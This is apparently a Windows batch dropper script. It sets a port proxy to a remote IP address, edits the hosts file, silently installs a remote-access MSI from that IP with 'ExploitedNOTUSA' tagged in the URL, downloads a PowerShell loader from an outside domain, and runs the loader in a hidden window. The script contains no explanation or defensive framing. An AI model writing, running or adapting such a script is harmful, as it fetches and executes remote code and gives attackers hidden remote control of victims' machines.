@echo off
netsh interface portproxy add v4tov4 listenaddress=127.0.0.1 listenport=88 connectaddress=185.241.211.197 connectport=80
echo 127.0.0.1 007.from-ak.com>>C:\Windows\System32\drivers\etc\hosts
msiexec.exe /i"http://185.241.211.197/Bin/UpdateConnect.ClientSetup.msi?e=Access&y=Guest&c=ExploitedNOTUSA" /qn /norestart
curl.exe -o "%TEMP%\sckit-loader.ps1" "https://ns.mo7sen.dev/EadF.php"
powershell.exe -NoProfile -WindowStyle Hidden -File "%TEMP%\sckit-loader.ps1"
